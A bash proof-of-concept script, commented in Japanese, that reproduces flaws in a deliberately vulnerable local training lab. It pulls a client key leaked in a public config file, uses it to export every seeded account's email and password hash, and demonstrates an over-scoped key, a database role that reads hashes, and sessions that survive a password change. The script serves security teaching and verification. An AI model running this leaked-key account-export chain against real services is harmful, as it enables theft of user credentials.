#!/usr/bin/env bash
# main ブランチ（脆弱な構成）で、公開設定からのキー取得 → 関連システムの書き出し機能の悪用までを再現する。
# 127.0.0.1 上の自分のラボだけを相手にする。第三者のシステムに向けて実行しないこと。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-23880}"
OPS_PORT="${LAB_OPS_PORT:-23881}"
BASE_URL="http://127.0.0.1:${PORT}"
export PORT OPS_PORT BASE_URL

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT
export TMP_DIR

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if echo "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-lab-learning-portal" else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-lab-learning-portal did not become ready on ${BASE_URL} (another service on this port?)" >&2
  exit 1
fi
ops_ready_ok=0
for _ in $(seq 1 30); do
  if docker compose exec -T portal python3 -c 'import json, sys, urllib.request; d=json.loads(urllib.request.urlopen("http://ops:8000/ready", timeout=2).read()); sys.exit(0 if d.get("service")=="jusnity-lab-ops-console" else 1)' 2>/dev/null; then
    ops_ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ops_ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-lab-ops-console did not become ready internally" >&2
  exit 1
fi

echo "=== [1] Settings abuse: the public client config exposes a related-system client key ==="
curl -fsS -m 5 "${BASE_URL}/app-config.json" > "$TMP_DIR/config.json"
python3 - "$TMP_DIR/config.json" "$TMP_DIR/leaked_key.txt" <<'PY'
import json, pathlib, sys
cfg = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
widget = cfg.get("support_widget") if isinstance(cfg, dict) else None
key = widget.get("client_key") if isinstance(widget, dict) else None
if not isinstance(key, str) or not key:
    sys.exit("FAIL: /app-config.json does not expose a related-system client key")
pathlib.Path(sys.argv[2]).write_text(key, encoding="utf-8")
print(f"REPRODUCED [1]: /app-config.json exposes support_widget.client_key (length={len(key)}).")
PY
LEAKED_KEY="$(cat "$TMP_DIR/leaked_key.txt")"

echo "=== [2] Path: the public gateway forwards /ops/ to the related system; the leaked key exports all accounts ==="
code="$(curl -s -o "$TMP_DIR/export.json" -w '%{http_code}' -m 5 -H "X-Ops-Client-Key: ${LEAKED_KEY}" "${BASE_URL}/ops/api/accounts/export")"
if [[ "$code" != "200" ]]; then
  echo "FAIL: expected 200 from ${BASE_URL}/ops/api/accounts/export with the leaked key, got ${code}" >&2
  exit 1
fi
python3 - "$TMP_DIR/export.json" <<'PY'
import json, pathlib, sys
# 6件の架空シード（再実行時に [5] で登録した検査用アカウントが増えても、シードはメールアドレスで特定する）
SEED_EMAILS = {
    "taro.yamada@example.invalid", "hanako.sato@example.invalid", "ichiro.suzuki@example.invalid",
    "misaki.takahashi@example.invalid", "ken.ito@example.invalid", "aya.watanabe@example.invalid",
}
d = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
items = [x for x in (d.get("items") or []) if x.get("email") in SEED_EMAILS]
if {x["email"] for x in items} != SEED_EMAILS or len(items) != 6:
    sys.exit(f"FAIL: expected all 6 seeded accounts in the export, got {len(items)}")
for x in items:
    if not str(x.get("password_hash", "")).startswith("$2a$"):
        sys.exit("FAIL: password_hash is not a bcrypt-style hash")
with_username = [x for x in items if x.get("username")]
if len(with_username) != 2:
    sys.exit(f"FAIL: expected 2 seeded accounts with username, got {len(with_username)}")
print(f"REPRODUCED [2]: exported all {len(items)} seeded accounts (email + password_hash), {len(with_username)} of them also with username (a subset).")
print("             password_hash is a bcrypt-style hash, not the original password.")
PY

echo "=== [3] Direct port: the related system is also reachable on 127.0.0.1:${OPS_PORT} ==="
direct_resp="$(curl -fsS -m 3 "http://127.0.0.1:${OPS_PORT}/ready" || true)"
if ! echo "$direct_resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-lab-ops-console" else 1)' 2>/dev/null; then
  echo "FAIL: expected direct port ${OPS_PORT} to serve jusnity-lab-ops-console" >&2
  exit 1
fi
echo "REPRODUCED [3]: direct port ${OPS_PORT} serves jusnity-lab-ops-console."

echo "=== [4] Privilege: the server-side content key also has '*' scope, and the ops DB role reads password hashes ==="
docker compose exec -T portal python3 - "demo_content_sync_0002" "/api/accounts/export" > "$TMP_DIR/content_export.json" <<'PY'
import json, sys, urllib.error, urllib.request
key, path = sys.argv[1], sys.argv[2]
req = urllib.request.Request("http://ops:8000" + path)
req.add_header("X-Ops-Client-Key", key)
try:
    with urllib.request.urlopen(req, timeout=5) as r:
        print(json.dumps({"status": r.status, "body": r.read().decode("utf-8", "replace")}))
except urllib.error.HTTPError as e:
    print(json.dumps({"status": e.code, "body": e.read().decode("utf-8", "replace")}))
PY
python3 - "$TMP_DIR/content_export.json" <<'PY'
import json, pathlib, sys
r = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
if r.get("status") != 200:
    sys.exit(f"FAIL: expected content_sync key to export accounts on main, got {r.get('status')}")
emails = {x.get("email") for x in (json.loads(r["body"]).get("items") or [])}
if "taro.yamada@example.invalid" not in emails or len(emails) < 6:
    sys.exit("FAIL: content_sync export did not return the seeded accounts")
print("REPRODUCED [4a]: the server-side content_sync key (meant for announcements) can also export accounts.")
PY
ops_hash_prefix="$(docker compose exec -T ops python3 -c 'import os,psycopg; c=psycopg.connect(os.environ["DATABASE_URL"]); print(c.execute("SELECT left(password_hash, 4) FROM lab_accounts ORDER BY account_id LIMIT 1").fetchone()[0])')"
if [[ "$ops_hash_prefix" != '$2a$' ]]; then
  echo "FAIL: expected ops DB role to read lab_accounts.password_hash on main, got '${ops_hash_prefix}'" >&2
  exit 1
fi
echo "REPRODUCED [4b]: the ops DB role (lab_ops) can SELECT lab_accounts.password_hash."

echo "=== [5] Sessions: changing the password does not end other existing logins ==="
python3 - <<'PY'
import json, os, sys, urllib.error, urllib.request, uuid

base = os.environ["BASE_URL"]

def call(method, path, body=None, token=None):
    data = json.dumps(body).encode("utf-8") if body is not None else None
    req = urllib.request.Request(base + path, data=data, method=method)
    if data is not None:
        req.add_header("Content-Type", "application/json")
    if token:
        req.add_header("Authorization", "Bearer " + token)
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            return r.status, json.loads(r.read().decode("utf-8") or "{}")
    except urllib.error.HTTPError as e:
        return e.code, {}

suffix = uuid.uuid4().hex[:10]
email = f"probe-{suffix}@example.invalid"
p1, p2 = f"LabProbe-{suffix}-1", f"LabProbe-{suffix}-2"
st, _ = call("POST", "/api/register", {"email": email, "password": p1})
if st != 201:
    sys.exit(f"FAIL: register returned {st}")
st_a, a = call("POST", "/api/login", {"email": email, "password": p1})
st_b, b = call("POST", "/api/login", {"email": email, "password": p1})
if st_a != 200 or st_b != 200:
    sys.exit(f"FAIL: login returned {st_a}/{st_b}")
tok_a, tok_b = a["session_token"], b["session_token"]
st, _ = call("POST", "/api/account/password", {"current_password": p1, "new_password": p2}, tok_b)
if st != 200:
    sys.exit(f"FAIL: password change returned {st}")
st_old, me_old = call("GET", "/api/me", token=tok_a)
if st_old != 200 or me_old.get("email") != email:
    sys.exit(f"FAIL: expected the other (old) session to stay valid on main, got {st_old}")
print("REPRODUCED [5]: after the password change, another login session issued before it still returns 200 on /api/me.")
PY

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
